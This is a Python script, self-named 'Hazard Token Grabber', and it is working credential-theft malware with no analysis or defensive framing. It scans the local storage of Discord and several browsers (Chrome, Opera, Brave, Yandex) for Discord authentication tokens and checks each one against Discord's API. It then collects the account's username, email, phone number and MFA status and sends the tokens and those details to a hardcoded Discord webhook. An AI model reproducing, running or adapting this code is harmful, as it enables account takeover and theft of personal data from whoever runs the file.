
import os
import re
import json
import base64
import requests
from datetime import datetime
from urllib.request import Request, urlopen

WEBHOOK_URL = "https://discord.com/api/webhooks/1440364560254238863/TD7UteY1Lgz1-eu03Zm98yUgRJ0cvbciq97ekFt2Kytf0HNXYlt6ltmVNJOENRbBqn0q"

class TokenGrabber:
    def __init__(self):
        self.baseurl = "https://discord.com/api/v9/users/@me"
        self.appdata = os.getenv("localappdata")
        self.roaming = os.getenv("appdata")
        self.tokens = []
        self.ids = []
        
    def get_tokens(self):
        """Extract Discord tokens"""
        paths = {
            'Discord': self.roaming + '\\Discord',
            'Discord Canary': self.roaming + '\\discordcanary',
            'Discord PTB': self.roaming + '\\discordptb',
            'Google Chrome': self.appdata + '\\Google\\Chrome\\User Data\\Default',
            'Opera': self.roaming + '\\Opera Software\\Opera Stable',
            'Brave': self.appdata + '\\BraveSoftware\\Brave-Browser\\User Data\\Default',
            'Yandex': self.appdata + '\\Yandex\\YandexBrowser\\User Data\\Default'
        }
        
        for name, path in paths.items():
            if not os.path.exists(path):
                continue
            
            self.search_tokens(path, name)
        
        return self.tokens
    
    def search_tokens(self, path, name):
        """Search for tokens in given path"""
        path += '\\Local Storage\\leveldb'
        
        if not os.path.exists(path):
            return
        
        for file_name in os.listdir(path):
            if not file_name.endswith('.log') and not file_name.endswith('.ldb'):
                continue
            
            try:
                with open(f'{path}\\{file_name}', 'r', errors='ignore') as f:
                    for line in f.readlines():
                        for regex in (r'[\w-]{24}\.[\w-]{6}\.[\w-]{27}', r'mfa\.[\w-]{84}'):
                            for token in re.findall(regex, line):
                                if self.validate_token(token):
                                    if token not in self.tokens:
                                        self.tokens.append(token)
            except:
                pass
    
    def validate_token(self, token):
        """Validate Discord token"""
        try:
            headers = {'Authorization': token}
            r = requests.get(self.baseurl, headers=headers)
            return r.status_code == 200
        except:
            return False
    
    def get_user_info(self, token):
        """Get user information from token"""
        try:
            headers = {'Authorization': token}
            r = requests.get(self.baseurl, headers=headers)
            if r.status_code == 200:
                data = r.json()
                return {
                    'username': data.get('username', 'Unknown'),
                    'id': data.get('id', 'Unknown'),
                    'email': data.get('email', 'None'),
                    'phone': data.get('phone', 'None'),
                    'mfa': data.get('mfa_enabled', False),
                    'verified': data.get('verified', False)
                }
        except:
            pass
        return None
    
    def send_webhook(self):
        """Send tokens to webhook"""
        if not self.tokens:
            return
        
        embed_data = {
            "embeds": [],
            "username": "Hazard Token Grabber",
            "avatar_url": "https://i.imgur.com/4M34hi2.png"
        }
        
        for token in self.tokens:
            info = self.get_user_info(token)
            if info:
                embed = {
                    "title": "🎣 Token Captured",
                    "color": 0xFF0000,
                    "fields": [
                        {"name": "Token", "value": f"```{token}```", "inline": False},
                        {"name": "Username", "value": info['username'], "inline": True},
                        {"name": "ID", "value": info['id'], "inline": True},
                        {"name": "Email", "value": info['email'], "inline": True},
                        {"name": "Phone", "value": info['phone'], "inline": True},
                        {"name": "MFA", "value": str(info['mfa']), "inline": True},
                        {"name": "Verified", "value": str(info['verified']), "inline": True}
                    ],
                    "footer": {"text": "Hazard Token Grabber"},
                    "timestamp": datetime.utcnow().isoformat()
                }
                embed_data["embeds"].append(embed)
        
        try:
            requests.post(WEBHOOK_URL, json=embed_data)
        except:
            pass

if __name__ == "__main__":
    grabber = TokenGrabber()
    grabber.get_tokens()
    grabber.send_webhook()
